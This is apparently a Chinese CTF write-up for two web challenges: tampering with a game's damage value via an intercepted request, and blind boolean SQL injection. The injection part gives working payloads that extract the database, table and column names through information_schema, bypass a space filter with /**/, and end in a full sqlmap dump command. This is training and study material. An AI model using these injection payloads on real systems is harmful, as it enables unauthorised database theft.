---
title: "26极客复现"
date: 2026-12-26
draft: false
tags: ["wp"]
---

##  保卫玉米

在get里面，传递name:

![image-20261031124908990](/26geek-wp/image-20261031124908990.png)

/join标签页，发送post：action=join

![image-20261031125007884](/26geek-wp/image-20261031125007884.png)

修改浏览器

![image-20261031130528258](/26geek-wp/image-20261031130528258.png)

抓包到攻击，修改伤害，响应中得到flag

![image-20261226143024146](/26geek-wp/image-20261226143024146.png)



##  丹特丽安の書架

![image-20261226172011999](/26geek-wp/image-20261226172011999.png)

![image-20261226172032027](/26geek-wp/image-20261226172032027.png)

先找到闭合是：‘

![image-20261226172314287](/26geek-wp/image-20261226172314287.png)从8开始报错，说明长度是8

![image-20261226172650648](/26geek-wp/image-20261226172650648.png)

```
?id=1' and (ascii(substr(database(),1,1))>100)%23
```

第一位是ascii115，对应s

![image-20261226172935748](/26geek-wp/image-20261226172935748.png)第二位121 y

![image-20261226173038462](/26geek-wp/image-20261226173038462.png)三位99 c

syclover

然后找表名时，一直报错

![image-20261226180703685](/26geek-wp/image-20261226180703685.png)因为空格被过滤，语法错误

/**/注释可以代替空格

```
?id=1'/**/and/**/(ascii(substr((select/**/table_name/**/from/**/information_schema.tables/**/where/**/table_schema='syclover'),1,1))>115)%23
```

![image-20261226181206681](/26geek-wp/image-20261226181206681.png)

表名s

一个一个试：security

修改limit 1，1报错，只有这个表名

```
?id=1'/**/and/**/((select/**/count(*)/**/from/**/information_schema.columns/**/where/**/table_schema='syclover'/**/and/**/table_name='security')>5)%23
```

![image-20261226184305632](/26geek-wp/image-20261226184305632.png)有4列



```
?id=1'/**/and/**/(ascii(substr((select/**/column_name/**/from/**/information_schema.columns/**/where/**/table_schema='syclover'/**/and/**/table_name='security'/**/limit/**/0,1),1,1))>1)%23
```

![image-20261226184720877](/26geek-wp/image-20261226184720877.png)

列名：id,title,au...,des...

然后可以一个一个找flag，这需要毅力

```
sqlmap -u "http://10087-adee3e2f-bed5-4b93-b9a2-16bc5c39f6f2.challenge.ctfplus.cn/?id=1" --batch --dbms=mysql --technique=B --tamper=space2comment --string="verdict yes" --threads=4 -D syclover -T security --dump
```

![image-20261226193523045](/26geek-wp/image-20261226193523045.png)